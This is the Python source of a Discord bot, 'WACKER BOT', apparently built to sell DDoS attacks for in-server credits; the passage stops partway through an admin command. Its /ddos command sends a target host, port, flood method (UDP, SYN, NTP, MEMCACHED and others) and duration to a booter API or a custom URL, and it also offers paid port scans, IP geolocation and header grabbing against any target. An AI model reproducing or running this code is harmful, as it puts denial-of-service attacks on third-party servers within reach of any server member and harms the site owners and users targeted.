import asyncio
import copy
import json
import logging
import pathlib
import re
import socket
import sqlite3
import sys
import threading
import time
from datetime import datetime, timezone
from urllib.parse import urlparse

import aiohttp
import discord
import psutil
from discord import app_commands
from discord.ext import commands, tasks

BASE = pathlib.Path(__file__).resolve().parent
CONFIG_PATH = BASE / "config.json"
DATA_DIR = BASE / "data"

logging.basicConfig(
    level=logging.INFO,
    format="%(asctime)s | %(levelname)-7s | %(message)s",
    stream=sys.stdout,
)
log = logging.getLogger("wacker")

# ---------------------------------------------------------------- palette
BRAND, OKC, WARNC, BADC, INFOC = 0x9B30FF, 0x2ECC71, 0xF1C40F, 0xE74C3C, 0x3498DB


def emb(title, desc=None, color=BRAND):
    e = discord.Embed(title=title, description=desc, color=color,
                      timestamp=datetime.now(timezone.utc))
    e.set_footer(text="WACKER BOT")
    return e


def e_ok(t, d=None): return emb(t, d, OKC)
def e_err(t, d=None): return emb(t, d, BADC)
def e_warn(t, d=None): return emb(t, d, WARNC)
def e_info(t, d=None): return emb(t, d, INFOC)


# ---------------------------------------------------------------- config
DEFAULTS = {
    "token": "", "owner_ids": [], "admin_role_ids": [], "access_role_ids": [],
    "profile": "hybrid", "provider": "simulate", "provider_api_key": "",
    "custom_api_url": "", "log_channel_id": 0, "maintenance": False,
    "maintenance_reason": "",
    "economy": {"start_credits": 50, "invite_reward": 10, "daily_reward": 25,
                "ipcheck_cost": 30, "portscan_cost": 15, "headers_cost": 10,
                "transfer_tax_percent": 5},
    "limits": {"max_concurrent_per_user": 2, "cooldown_seconds": 20, "max_duration": 300},
    "modes": {
        "low": {"cost": 5, "duration": 60, "power": "1x", "method": "UDP"},
        "medium": {"cost": 15, "duration": 120, "power": "3x", "method": "UDP"},
        "high": {"cost": 40, "duration": 180, "power": "8x", "method": "TCP"},
        "nuke": {"cost": 100, "duration": 300, "power": "MAX", "method": "HTTP"},
    },
    "monitor": {"enabled": True, "interval": 30, "cpu_threshold": 85,
                "ram_threshold": 85, "cooldown": 900},
}


def _merge(base, over):
    out = copy.deepcopy(base)
    for k, v in over.items():
        out[k] = _merge(out[k], v) if isinstance(v, dict) and isinstance(out.get(k), dict) else v
    return out


class Config:
    def __init__(self):
        self._d = copy.deepcopy(DEFAULTS)
        self.load()

    def load(self):
        if not CONFIG_PATH.exists():
            raise SystemExit("config.json missing - run install.sh")
        self._d = _merge(DEFAULTS, json.loads(CONFIG_PATH.read_text()))

    def save(self):
        CONFIG_PATH.write_text(json.dumps(self._d, indent=2))

    def get(self, *keys, default=None):
        cur = self._d
        for k in keys:
            if not isinstance(cur, dict) or k not in cur:
                return default
            cur = cur[k]
        return cur

    def set(self, *keys, value):
        cur = self._d
        for k in keys[:-1]:
            cur = cur.setdefault(k, {})
        cur[keys[-1]] = value

    @property
    def token(self): return self._d.get("token", "")

    @property
    def owner_ids(self): return [int(i) for i in self._d.get("owner_ids", []) if i]

    @property
    def admin_role_ids(self): return [int(i) for i in self._d.get("admin_role_ids", []) if i]

    @property
    def access_role_ids(self): return [int(i) for i in self._d.get("access_role_ids", []) if i]

    @property
    def profile(self): return self._d.get("profile", "hybrid")

    @property
    def maintenance(self): return bool(self._d.get("maintenance"))

    def mode(self, n): return self._d["modes"].get(n)

    def is_owner(self, uid): return uid in self.owner_ids


# ---------------------------------------------------------------- database
SCHEMA = """
PRAGMA journal_mode=WAL;
CREATE TABLE IF NOT EXISTS users(user_id INTEGER PRIMARY KEY, credits INTEGER NOT NULL DEFAULT 0,
  earned INTEGER NOT NULL DEFAULT 0, spent INTEGER NOT NULL DEFAULT 0,
  invites INTEGER NOT NULL DEFAULT 0, banned INTEGER NOT NULL DEFAULT 0,
  last_daily INTEGER NOT NULL DEFAULT 0, created_at INTEGER NOT NULL DEFAULT 0);
CREATE TABLE IF NOT EXISTS attacks(id INTEGER PRIMARY KEY AUTOINCREMENT, user_id INTEGER NOT NULL,
  target TEXT NOT NULL, port INTEGER NOT NULL, method TEXT NOT NULL, mode TEXT NOT NULL,
  duration INTEGER NOT NULL, cost INTEGER NOT NULL, provider TEXT NOT NULL,
  status TEXT NOT NULL, started_at INTEGER NOT NULL);
CREATE TABLE IF NOT EXISTS recon(id INTEGER PRIMARY KEY AUTOINCREMENT, user_id INTEGER NOT NULL,
  kind TEXT NOT NULL, target TEXT NOT NULL, cost INTEGER NOT NULL, created_at INTEGER NOT NULL);
CREATE TABLE IF NOT EXISTS audit(id INTEGER PRIMARY KEY AUTOINCREMENT, actor_id INTEGER NOT NULL,
  action TEXT NOT NULL, detail TEXT NOT NULL, created_at INTEGER NOT NULL);
CREATE TABLE IF NOT EXISTS blacklist(target TEXT PRIMARY KEY, added_by INTEGER NOT NULL,
  created_at INTEGER NOT NULL);
"""


class DB:
    def __init__(self, path):
        path.parent.mkdir(parents=True, exist_ok=True)
        self._l = threading.RLock()
        self._c = sqlite3.connect(path, check_same_thread=False)
        self._c.row_factory = sqlite3.Row
        with self._l:
            self._c.executescript(SCHEMA)
            self._c.commit()

    def _x(self, sql, p=()):
        with self._l:
            cur = self._c.execute(sql, p)
            self._c.commit()
            return cur

    def all(self, sql, p=()):
        with self._l:
            return self._c.execute(sql, p).fetchall()

    def one(self, sql, p=()):
        r = self.all(sql, p)
        return r[0] if r else None

    def ensure(self, uid, start=0):
        if self.one("SELECT 1 FROM users WHERE user_id=?", (uid,)):
            return
        self._x("INSERT INTO users(user_id,credits,earned,created_at) VALUES(?,?,?,?)",
                (uid, start, start, int(time.time())))

    def user(self, uid): return self.one("SELECT * FROM users WHERE user_id=?", (uid,))
    def bal(self, uid):
        r = self.user(uid)
        return int(r["credits"]) if r else 0
    def add(self, uid, n, earned=True):
        if earned:
            self._x("UPDATE users SET credits=credits+?,earned=earned+? WHERE user_id=?", (n, max(n, 0), uid))
        else:
            self._x("UPDATE users SET credits=credits+? WHERE user_id=?", (n, uid))
    def take(self, uid, n):
        self._x("UPDATE users SET credits=credits-?,spent=spent+? WHERE user_id=?", (n, max(n, 0), uid))
    def setbal(self, uid, n): self._x("UPDATE users SET credits=? WHERE user_id=?", (n, uid))
    def ban(self, uid, on): self._x("UPDATE users SET banned=? WHERE user_id=?", (1 if on else 0, uid))
    def daily(self, uid): self._x("UPDATE users SET last_daily=? WHERE user_id=?", (int(time.time()), uid))
    def invite(self, uid): self._x("UPDATE users SET invites=invites+1 WHERE user_id=?", (uid,))
    def top(self, n=10):
        return self.all("SELECT user_id,credits,invites FROM users ORDER BY credits DESC LIMIT ?", (n,))
    def attack(self, uid, tgt, port, mth, mode, dur, cost, prov, status):
        return self._x("""INSERT INTO attacks(user_id,target,port,method,mode,duration,cost,
                        provider,status,started_at) VALUES(?,?,?,?,?,?,?,?,?,?)""",
                       (uid, tgt, port, mth, mode, dur, cost, prov, status, int(time.time()))).lastrowid
    def attack_status(self, aid, s): self._x("UPDATE attacks SET status=? WHERE id=?", (s, aid))
    def active(self, uid):
        r = self.one("SELECT COUNT(*) c FROM attacks WHERE user_id=? AND status='running'", (uid,))
        return int(r["c"]) if r else 0
    def atk_totals(self, uid):
        r = self.one("SELECT COUNT(*) t, COALESCE(SUM(cost),0) s, COALESCE(SUM(duration),0) d FROM attacks WHERE user_id=?", (uid,))
        return dict(r)
    def log_recon(self, uid, k, t, c):
        self._x("INSERT INTO recon(user_id,kind,target,cost,created_at) VALUES(?,?,?,?,?)",
                (uid, k, t, c, int(time.time())))
    def recon_totals(self, uid):
        r = self.one("SELECT COUNT(*) t, COALESCE(SUM(cost),0) s FROM recon WHERE user_id=?", (uid,))
        return dict(r)
    def audit(self, actor, act, det):
        self._x("INSERT INTO audit(actor_id,action,detail,created_at) VALUES(?,?,?,?)",
                (actor, act, det, int(time.time())))
    def audits(self, n=20): return self.all("SELECT * FROM audit ORDER BY id DESC LIMIT ?", (n,))
    def bl_add(self, t, by):
        self._x("INSERT OR IGNORE INTO blacklist(target,added_by,created_at) VALUES(?,?,?)",
                (t, by, int(time.time())))
    def bl_del(self, t): self._x("DELETE FROM blacklist WHERE target=?", (t,))
    def bl_all(self): return self.all("SELECT target FROM blacklist ORDER BY target")
    def bl_has(self, t): return self.one("SELECT 1 FROM blacklist WHERE target=?", (t,)) is not None


# ---------------------------------------------------------------- economy
class NoCredits(Exception):
    def __init__(self, cost, bal):
        self.cost, self.bal = cost, bal
        super().__init__(f"{cost}>{bal}")


class Economy:
    def __init__(self, bot):
        self.bot, self.db, self.cfg = bot, bot.db, bot.cfg

    def ensure(self, uid): self.db.ensure(uid, int(self.cfg.get("economy", "start_credits", default=50)))
    def bal(self, uid):
        self.ensure(uid)
        return self.db.bal(uid)
    def unlimited(self, uid): return self.cfg.is_owner(uid)

    def charge(self, uid, cost):
        if self.unlimited(uid):
            return
        self.ensure(uid)
        if self.db.bal(uid) < cost:
            raise NoCredits(cost, self.db.bal(uid))
        self.db.take(uid, cost)

    def refund(self, uid, cost):
        if not self.unlimited(uid):
            self.db.add(uid, cost, earned=False)

    def grant(self, uid, n, actor=None):
        self.ensure(uid)
        self.db.add(uid, n)
        if actor:
            self.db.audit(actor, "credits.give", f"{uid} +{n}")

    def take(self, uid, n, actor=None):
        self.ensure(uid)
        self.db.take(uid, n)
        if actor:
            self.db.audit(actor, "credits.take", f"{uid} -{n}")

    def transfer(self, a, b, n):
        tax = n * int(self.cfg.get("economy", "transfer_tax_percent", default=5)) // 100
        self.db.take(a, n)
        self.db.add(b, n - tax, earned=False)
        self.db.audit(a, "credits.transfer", f"{a}->{b} {n}")
        return n - tax


# ---------------------------------------------------------------- recon
HOST_RE = re.compile(r"^(?=.{1,253}$)(?!-)[A-Za-z0-9-]{1,63}(?<!-)(\.(?!-)[A-Za-z0-9-]{1,63}(?<!-))*\.?$")
PORTS = [21, 22, 23, 25, 53, 80, 110, 111, 135, 139, 143, 443, 445, 993, 995, 1433,
         1521, 2049, 3000, 3306, 3389, 5000, 5432, 5900, 6379, 8000, 8080, 8443,
         8888, 9000, 9200, 27017]
METHODS = {"UDP", "TCP", "HTTP", "HTTPS", "SYN", "DNS", "NTP", "MEMCACHED", "MCBOT",
           "CHARGEN", "CLDAP", "ASYNCH", "VSE", "CONNECTION", "BYPASS"}
UA = "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0 Safari/537.36"


class BadTarget(Exception):
    pass


def parse_target(raw):
    raw = raw.strip()
    if not raw:
        raise BadTarget("empty target")
    port = None
    if raw.startswith(("http://", "https://")):
        u = urlparse(raw)
        host = u.hostname or ""
        port = u.port
    elif raw.count(":") == 1 and not raw.startswith("["):
        h, _, p = raw.partition(":")
        host = h
        port = int(p) if p.isdigit() else None
    else:
        host = raw
    host = host.strip("[]").rstrip(".")
    if not host:
        raise BadTarget("no host found")
    try:
        socket.inet_aton(host)
        return host, port
    except OSError:
        pass
    if not HOST_RE.match(host):
        raise BadTarget(f"`{host}` is not a valid host")
    return host.lower(), port


async def resolve(host):
    loop = asyncio.get_running_loop()
    try:
        infos = await loop.getaddrinfo(host, None, proto=socket.IPPROTO_TCP)
    except socket.gaierror as exc:
        raise BadTarget(f"DNS failed: {exc}") from exc
    out = []
    for i in infos:
        if i[4][0] not in out:
            out.append(i[4][0])
    return out


async def geo(session, ips):
    if not ips:
        return []
    url = ("http://ip-api.com/batch?fields=status,country,city,isp,org,as,reverse,query")
    try:
        async with session.post(url, json=ips[:100], timeout=aiohttp.ClientTimeout(total=12)) as r:
            d = await r.json(content_type=None)
            return d if isinstance(d, list) else []
    except Exception:
        return []


async def scan(host, ports, timeout=1.2):
    found = []
    sem = asyncio.Semaphore(80)

    async def probe(p):
        async with sem:
            try:
                _, w = await asyncio.wait_for(asyncio.open_connection(host, p), timeout)
                w.close()
                found.append(p)
            except Exception:
                pass

    await asyncio.gather(*(probe(p) for p in ports))
    return sorted(found)


async def grab_headers(url):
    if not url.startswith(("http://", "https://")):
        url = "http://" + url
    out = {"url": url}
    try:
        async with aiohttp.ClientSession(timeout=aiohttp.ClientTimeout(total=12),
                                         headers={"User-Agent": UA}) as s:
            async with s.get(url, allow_redirects=False) as r:
                out["status"] = r.status
                out["headers"] = dict(r.headers)
    except Exception as exc:
        out["error"] = str(exc)
    return out


# ---------------------------------------------------------------- attacks
async def fire(session, cfg, host, port, method, dur):
    prov = cfg.get("provider", default="simulate")
    if prov == "simulate":
        return True, "simulated (no packets sent)"
    if prov == "cybermoon":
        key = cfg.get("provider_api_key", default="")
        if not key:
            return False, "no API key configured"
        try:
            async with session.post("https://api.cybermoon.biz/attack", timeout=aiohttp.ClientTimeout(total=20),
                                    json={"key": key, "host": host, "port": port,
                                          "time": dur, "method": method}) as r:
                text = (await r.text())[:250]
                low = text.lower()
                bad = r.status >= 400 or any(w in low for w in
                                             ("error", "fail", "invalid", "limit", "expired", "denied"))
                return not bad, text or f"HTTP {r.status}"
        except Exception as exc:
            return False, f"provider error: {exc}"
    if prov == "custom":
        tpl = cfg.get("custom_api_url", default="")
        if not tpl:
            return False, "no custom URL configured"
        url = (tpl.replace("{key}", cfg.get("provider_api_key", default=""))
                  .replace("{host}", host).replace("{port}", str(port))
                  .replace("{time}", str(dur)).replace("{method}", method))
        try:
            async with session.get(url, timeout=aiohttp.ClientTimeout(total=20)) as r:
                return r.status < 400, (await r.text())[:250] or f"HTTP {r.status}"
        except Exception as exc:
            return False, f"custom error: {exc}"
    return False, f"unknown provider `{prov}`"


# ---------------------------------------------------------------- bot
COGS = ["General", "EconomyCog", "Recon", "Attack", "Admin", "Owner", "Monitor", "Invites"]
EXEMPT_MAINT = {"help", "ping", "owner maintenance", "owner emergency", "owner reload"}
EXEMPT_ROLE = {"help", "ping", "balance", "daily", "invites", "leaderboard", "transfer",
               "status", "stats", "owner maintenance", "owner emergency", "owner reload",
               "credits give", "credits take", "credits set", "credits reset", "audit"}


def admin_only():
    async def pred(i):
        if i.client.is_admin(i.user):
            return True
        raise app_commands.CheckFailure("Admin role required.")
    return app_commands.check(pred)


def owner_only():
    async def pred(i):
        if i.client.cfg.is_owner(i.user.id):
            return True
        raise app_commands.CheckFailure("Owner only.")
    return app_commands.check(pred)


class Wacker(commands.Bot):
    def __init__(self):
        intents = discord.Intents.default()
        intents.members = True
        intents.message_content = True
        super().__init__(command_prefix="w!", intents=intents, help_command=None)
        self.cfg = Config()
        DATA_DIR.mkdir(parents=True, exist_ok=True)
        self.db = DB(DATA_DIR / "wacker.db")
        self.economy = Economy(self)
        self.session = None
        self.cd = {}
        self.tasks_map = {}

    async def setup_hook(self):
        self.session = aiohttp.ClientSession(headers={"User-Agent": "WackerBot/1.0"},
                                             timeout=aiohttp.ClientTimeout(total=25))
        self.tree.interaction_check = self.gcheck
        self.tree.on_error = self.on_err
        for name in COGS:
            await self.add_cog(globals()[name](self))
        await self.tree.sync()
        log.info("synced")

    async def close(self):
        if self.session:
            await self.session.close()
        await super().close()

    async def on_ready(self):
        log.info("ready as %s", self.user)
        await self.change_presence(activity=discord.Activity(
            type=discord.ActivityType.watching, name="/help · WACKER"))
        for oid in self.cfg.owner_ids:
            try:
                u = self.get_user(oid) or await self.fetch_user(oid)
                await u.send(embed=e_ok("WACKER BOT online",
                                        f"profile `{self.cfg.profile}` · provider `{self.cfg.get('provider')}`"))
            except Exception:
                pass

    def is_admin(self, m):
        return self.cfg.is_owner(m.id) or bool({r.id for r in m.roles} & set(self.cfg.admin_role_ids))

    def has_access(self, m):
        if self.is_admin(m) or not self.cfg.access_role_ids:
            return True
        return bool({r.id for r in m.roles} & set(self.cfg.access_role_ids))

    async def gcheck(self, i):
        name = i.command.qualified_name if i.command else ""
        if i.guild is None and not name.startswith("owner"):
            await i.response.send_message(embed=e_err("Server only"), ephemeral=True)
            return False
        if self.cfg.maintenance and name not in EXEMPT_MAINT and not self.cfg.is_owner(i.user.id):
            await i.response.send_message(embed=e_warn(
                "Maintenance", self.cfg.get("maintenance_reason", default="") or "not specified"),
                ephemeral=True)
            return False
        if i.guild and name not in EXEMPT_ROLE and not self.has_access(i.user):
            await i.response.send_message(embed=e_err("Access denied", "You need the access role."),
                                          ephemeral=True)
            return False
        if i.guild:
            row = self.db.user(i.user.id)
            if row and row["banned"]:
                await i.response.send_message(embed=e_err("Blacklisted"), ephemeral=True)
                return False
        return True

    async def on_err(self, i, error):
        if isinstance(error, NoCredits):
            e = e_err("Not enough credits",
                      f"Costs **{error.cost}**, you have **{error.bal}**.\n"
                      f"Use `/daily`, invite people, or ask an admin.")
        elif isinstance(error, app_commands.CommandOnCooldown):
            e = e_warn("Slow down", f"`{error.retry_after:.1f}s`")
        elif isinstance(error, app_commands.CheckFailure):
            e = e_err("Not allowed", str(error) or "check failed")
        else:
            log.exception("cmd error", exc_info=error)
            e = e_err("Error", f"`{type(error).__name__}: {error}`")
        try:
            if i.response.is_done():
                await i.followup.send(embed=e, ephemeral=True)
            else:
                await i.response.send_message(embed=e, ephemeral=True)
        except discord.HTTPException:
            pass

    async def on_message(self, msg):
        if msg.author.bot or not msg.guild or not msg.content.startswith("w!"):
            return
        name = msg.content[2:].split()[0].lower() if len(msg.content) > 2 else ""
        if name and self.tree.get_command(name):
            await msg.reply(embed=e_info("Slash only", f"Use `/{name}`"), mention_author=False)


# ---------------------------------------------------------------- cogs
class General(commands.Cog):
    def __init__(self, bot):
        self.bot, self.cfg = bot, bot.cfg
        self.t0 = time.time()

    @app_commands.command(name="ping", description="Latency and uptime")
    async def ping(self, i):
        await i.response.send_message(embed=e_info(
            "Pong", f"`{self.bot.latency * 1000:.0f} ms` · up `{int(time.time() - self.t0)}s`"),
            ephemeral=True)

    @app_commands.command(name="help", description="All commands")
    async def help(self, i):
        eco = self.cfg.get("economy", default={})
        e = emb("WACKER BOT", f"profile `{self.cfg.profile}` · owners are unlimited")
        e.add_field(name="Attack", inline=False,
                    value="`/ddos <target> <mode> [method] [port]`\n`/status` `/cancel <id>`")
        modes = self.cfg.get("modes", default={}) or {}
        e.add_field(name="Modes", inline=False, value="\n".join(
            f"`{n}` — {d.get('cost')} cr · {d.get('duration')}s · {d.get('power')}"
            for n, d in modes.items()) or "—")
        e.add_field(name="Recon", inline=False, value=(
            f"`/ip-check` {eco.get('ipcheck_cost')} · `/port-scan` {eco.get('portscan_cost')} · "
            f"`/headers` {eco.get('headers_cost')}"))
        e.add_field(name="Economy", inline=False, value=(
            f"`/balance` `/daily` (+{eco.get('daily_reward')}) `/transfer` `/invites` "
            f"`/leaderboard`\ninvite a human → +{eco.get('invite_reward')}"))
        e.add_field(name="Admin", inline=False, value="`/credits` `/audit` `/userinfo` `/blacklist`")
        e.add_field(name="Owner", inline=False, value="`/owner maintenance|emergency|provider|reload|setrole`")
        await i.response.send_message(embed=e, ephemeral=True)

    @app_commands.command(name="stats", description="Bot and host stats")
    async def stats(self, i):
        m = psutil.virtual_memory()
        u = self.bot.db.one("SELECT COUNT(*) u, COALESCE(SUM(credits),0) p FROM users")
        a = self.bot.db.one("SELECT COUNT(*) c FROM attacks")
        e = emb("Statistics")
        e.add_field(name="Guilds", value=len(self.bot.guilds))
        e.add_field(name="Users", value=u["u"])
        e.add_field(name="Credit pool", value=u["p"])
        e.add_field(name="Attacks", value=a["c"])
        e.add_field(name="CPU", value=f"{psutil.cpu_percent(interval=0.3):.1f}%")
        e.add_field(name="RAM", value=f"{m.percent:.1f}%")
        e.add_field(name="Uptime", value=f"{int(time.time() - self.t0)}s")
        await i.response.send_message(embed=e)


class EconomyCog(commands.Cog):
    def __init__(self, bot):
        self.bot, self.cfg = bot, bot.cfg

    @app_commands.command(name="balance", description="Your credits")
    async def balance(self, i, member: discord.Member | None = None):
        t = member or i.user
        row = self.bot.db.user(t.id) or {}
        s = " · unlimited" if self.cfg.is_owner(t.id) else ""
        await i.response.send_message(embed=emb(f"Balance — {t.display_name}",
            f"**{self.bot.economy.bal(t.id)}**{s}\ninvites `{row.get('invites', 0) if row else 0}`"),
            ephemeral=True)

    @app_commands.command(name="daily", description="Collect daily credits")
    async def daily(self, i):
        self.bot.economy.ensure(i.user.id)
        row = self.bot.db.user(i.user.id)
        left = 86400 - (int(time.time()) - int(row["last_daily"]))
        if left > 0:
            await i.response.send_message(embed=e_warn("Already collected",
                f"`{left // 3600}h {left % 3600 // 60}m` left"), ephemeral=True)
            return
        r = int(self.cfg.get("economy", "daily_reward", default=25))
        self.bot.db.daily(i.user.id)
        self.bot.economy.grant(i.user.id, r)
        await i.response.send_message(embed=e_ok("Collected", f"+**{r}** credits"))

    @app_commands.command(name="transfer", description="Send credits")
    async def transfer(self, i, member: discord.Member, amount: app_commands.Range[int, 1, 100000]):
        if member.id == i.user.id or member.bot:
            await i.response.send_message(embed=e_err("Pick a human other than you"), ephemeral=True)
            return
        bal = self.bot.economy.bal(i.user.id)
        if bal < amount:
            raise NoCredits(amount, bal)
        got = self.bot.economy.transfer(i.user.id, member.id, amount)
        await i.response.send_message(embed=e_ok("Sent",
            f"{member.mention} got **{got}**" + (f" (tax {amount - got})" if amount != got else "")))

    @app_commands.command(name="invites", description="Your invite count")
    async def invites(self, i):
        row = self.bot.db.user(i.user.id)
        await i.response.send_message(embed=emb("Invites",
            f"**{row['invites'] if row else 0}** people · {self.cfg.get('economy', 'invite_reward')} credits each"),
            ephemeral=True)

    @app_commands.command(name="leaderboard", description="Top holders")
    async def leaderboard(self, i):
        rows = self.bot.db.top(10)
        if not rows:
            await i.response.send_message(embed=e_info("Empty"), ephemeral=True)
            return
        await i.response.send_message(embed=emb("Leaderboard", "\n".join(
            f"`{n}.` <@{r['user_id']}> — **{r['credits']}**" for n, r in enumerate(rows, 1))))


class Recon(commands.Cog):
    def __init__(self, bot):
        self.bot, self.cfg = bot, bot.cfg

    @app_commands.command(name="ip-check", description="Resolve host, ASN and geo")
    async def ip_check(self, i, target: str):
        await i.response.defer()
        try:
            host, _ = parse_target(target)
        except BadTarget as exc:
            await i.followup.send(embed=e_err("Bad target", str(exc)))
            return
        cost = int(self.cfg.get("economy", "ipcheck_cost", default=30))
        self.bot.economy.charge(i.user.id, cost)
        self.bot.db.log_recon(i.user.id, "ip-check", host, cost)
        try:
            ips = await resolve(host)
        except BadTarget as exc:
            await i.followup.send(embed=e_err("Lookup failed", str(exc)))
            return
        data = await geo(self.bot.session, ips)
        e = emb(f"Recon — {host}", f"{len(ips)} address(es) · `{cost}` credits")
        e.add_field(name="IPs", value="\n".join(f"`{x}`" for x in ips[:20]), inline=False)
        for d in data[:4]:
            if d.get("status") != "success":
                continue
            e.add_field(name=d.get("query", "?"), inline=False, value=(
                f"{d.get('country', '?')} / {d.get('city', '?')}\n"
                f"ISP `{d.get('isp', '?')}`\nAS `{d.get('as', '?')}`\nPTR `{d.get('reverse') or '—'}`"))
        await i.followup.send(embed=e)

    @app_commands.command(name="port-scan", description="Scan common TCP ports")
    async def port_scan(self, i, target: str):
        await i.response.defer()
        try:
            host, _ = parse_target(target)
        except BadTarget as exc:
            await i.followup.send(embed=e_err("Bad target", str(exc)))
            return
        cost = int(self.cfg.get("economy", "portscan_cost", default=15))
        self.bot.economy.charge(i.user.id, cost)
        self.bot.db.log_recon(i.user.id, "port-scan", host, cost)
        found = await scan(host, PORTS)
        e = (e_ok if found else e_warn)(f"Ports — {host}",
            ", ".join(f"`{p}`" for p in found) or "nothing answered")
        e.set_footer(text=f"{len(PORTS)} probed · {cost} credits")
        await i.followup.send(embed=e)

    @app_commands.command(name="headers", description="Grab HTTP headers")
    async def headers(self, i, url: str):
        await i.response.defer()
        cost = int(self.cfg.get("economy", "headers_cost", default=10))
        self.bot.economy.charge(i.user.id, cost)
        self.bot.db.log_recon(i.user.id, "headers", url, cost)
        r = await grab_headers(url)
        if "error" in r:
            await i.followup.send(embed=e_err("Failed", r["error"]))
            return
        keep = {k: v for k, v in r["headers"].items() if k.lower() in {
            "server", "x-powered-by", "cf-ray", "via", "content-type", "location",
            "x-generator", "x-aspnet-version", "x-cache", "x-frame-options"}}
        e = emb(f"Headers — {r['url']}", f"status `{r['status']}`")
        e.add_field(name="Signature", inline=False,
                    value="\n".join(f"`{k}`: {v[:80]}" for k, v in list(keep.items())[:12]) or "none")
        e.set_footer(text=f"{cost} credits")
        await i.followup.send(embed=e)


class Attack(commands.Cog):
    MODES = [app_commands.Choice(name="low — cheap", value="low"),
             app_commands.Choice(name="medium — balanced", value="medium"),
             app_commands.Choice(name="high — strong", value="high"),
             app_commands.Choice(name="nuke — max", value="nuke")]

    def __init__(self, bot):
        self.bot, self.cfg = bot, bot.cfg

    @app_commands.command(name="ddos", description="Launch an attack")
    @app_commands.choices(mode=MODES)
    async def ddos(self, i, target: str, mode: app_commands.Choice[str],
                   method: str | None = None, port: app_commands.Range[int, 1, 65535] | None = None):
        if self.cfg.profile == "recon":
            await i.response.send_message(embed=e_err("Attacks disabled on this instance"), ephemeral=True)
            return
        await i.response.defer()

        md = self.cfg.mode(mode.value)
        if not md:
            await i.followup.send(embed=e_err("Unknown mode"))
            return
        try:
            host, pport = parse_target(target)
        except BadTarget as exc:
            await i.followup.send(embed=e_err("Bad target", str(exc)))
            return
        if self.bot.db.bl_has(host):
            await i.followup.send(embed=e_err("Blacklisted", f"`{host}`"))
            return

        fport = port or pport or (443 if mode.value == "nuke" else 80)
        fmeth = (method or md.get("method") or "UDP").upper()
        if fmeth not in METHODS:
            await i.followup.send(embed=e_err("Bad method", ", ".join(sorted(METHODS))))
            return

        lim = self.cfg.get("limits", default={}) or {}
        if not self.cfg.is_owner(i.user.id):
            cd = int(lim.get("cooldown_seconds", 20))
            left = cd - (time.time() - self.bot.cd.get(i.user.id, 0))
            if left > 0:
                await i.followup.send(embed=e_warn("Cooldown", f"`{left:.0f}s`"))
                return
            mc = int(lim.get("max_concurrent_per_user", 2))
            if self.bot.db.active(i.user.id) >= mc:
                await i.followup.send(embed=e_warn("Too many running", f"limit `{mc}`"))
                return

        cost = int(md.get("cost", 0))
        self.bot.economy.charge(i.user.id, cost)
        dur = min(int(md.get("duration", 60)), int(lim.get("max_duration", 300)))
        self.bot.cd[i.user.id] = time.time()

        try:
            ips = await resolve(host)
        except BadTarget as exc:
            self.bot.economy.refund(i.user.id, cost)
            await i.followup.send(embed=e_err("DNS failed, refunded", str(exc)))
            return

        good, detail = await fire(self.bot.session, self.cfg, ips[0], fport, fmeth, dur)
        aid = self.bot.db.attack(i.user.id, host, fport, fmeth, mode.value, dur, cost,
                                 self.cfg.get("provider"), "running" if good else "failed")
        if not good:
            self.bot.economy.refund(i.user.id, cost)
            await i.followup.send(embed=e_err("Rejected (refunded)", f"`{detail[:200]}`"))
            return

        e = e_ok(f"Attack #{aid} launched", f"**{host}** → `{ips[0]}`")
        e.add_field(name="Port", value=f"`{fport}`")
        e.add_field(name="Method", value=f"`{fmeth}`")
        e.add_field(name="Mode", value=f"`{mode.value}` ({md.get('power')})")
        e.add_field(name="Duration", value=f"`{dur}s`")
        e.add_field(name="Charged", value="unlimited" if self.cfg.is_owner(i.user.id) else f"`{cost}`")
        e.set_footer(text=f"{self.cfg.get('provider')} · {detail[:110]}")
        await i.followup.send(embed=e)

        t = asyncio.create_task(self._expire(aid, dur))
        self.bot.tasks_map[aid] = t
        t.add_done_callback(lambda _t, k=aid: self.bot.tasks_map.pop(k, None))

        ch = self.bot.get_channel(self.cfg.get("log_channel_id", default=0) or 0)
        if ch:
            try:
                await ch.send(embed=e_info(f"Attack #{aid}",
                    f"{i.user.mention} → `{host}:{fport}` `{fmeth}` `{mode.value}` `-{cost}`"))
            except Exception:
                pass

    async def _expire(self, aid, dur):
        await asyncio.sleep(dur)
        self.bot.db.attack_status(aid, "finished")

    @app_commands.command(name="status", description="Your running attacks")
    async def status(self, i):
        rows = self.bot.db.all(
            "SELECT * FROM attacks WHERE user_id=? AND status='running' ORDER BY id DESC", (i.user.id,))
        if not rows:
            await i.response.send_message(embed=e_info("Nothing running"), ephemeral=True)
            return
        await i.response.send_message(embed=emb("Running", "\n".join(
            f"`#{r['id']}` {r['target']}:{r['port']} `{r['method']}` `{r['duration']}s`" for r in rows)),
            ephemeral=True)

    @app_commands.command(name="cancel", description="Stop tracking an attack")
    async def cancel(self, i, attack_id: int):
        r = self.bot.db.one("SELECT * FROM attacks WHERE id=?", (attack_id,))
        if not r or r["user_id"] != i.user.id:
            await i.response.send_message(embed=e_err("Not yours"), ephemeral=True)
            return
        t = self.bot.tasks_map.get(attack_id)
        if t:
            t.cancel()
        self.bot.db.attack_status(attack_id, "cancelled")
        await i.response.send_message(embed=e_ok("Cancelled", f"#{attack_id}"), ephemeral=True)


class Admin(commands.Cog):
    def __init__(self, bot):
        self.bot, self.cfg = bot, bot.cfg

    grp = app_commands.Group(name="credits", description="Credit management")

    @grp.command(name="give", description="Add credits")
    @admin_only()
    async def give(self, i, member: discord.Member, amount: app_commands.Range[int, 1, 1000000]):
        self.bot.economy.grant(member.id, amount, i.user.id)
        await i.response.send_message(embed=e_ok("Granted", f"{member.mention} +**{amount}**"))

    @grp.command(name="take", description="Remove credits")
    @admin_only()
    async def take(self, i, member: discord.Member, amount: app_commands.Range[int, 1, 1000000]):
        self.bot.economy.take(member.id, amount, i.user.id)
        await i.response.send_message(embed=e_ok("Removed", f"{member.mention} -**{amount}**"))

    @grp.command(name="set", description="Set balance")
    @admin_only()
    async def setbal(self, i, member: discord.Member, amount: app_commands.Range[int, 0, 10000000]):
        self.bot.economy.ensure(member.id)
        self.bot.db.setbal(member.id, amount)
        self.bot.db.audit(i.user.id, "credits.set", f"{member.id}={amount}")
        await i.response.send_message(embed=e_ok("Set", f"{member.mention} → **{amount}**"))

    @grp.command(name="reset", description="Reset to start balance")
    @admin_only()
    async def reset(self, i, member: discord.Member):
        s = int(self.cfg.get("economy", "start_credits", default=50))
        self.bot.economy.ensure(member.id)
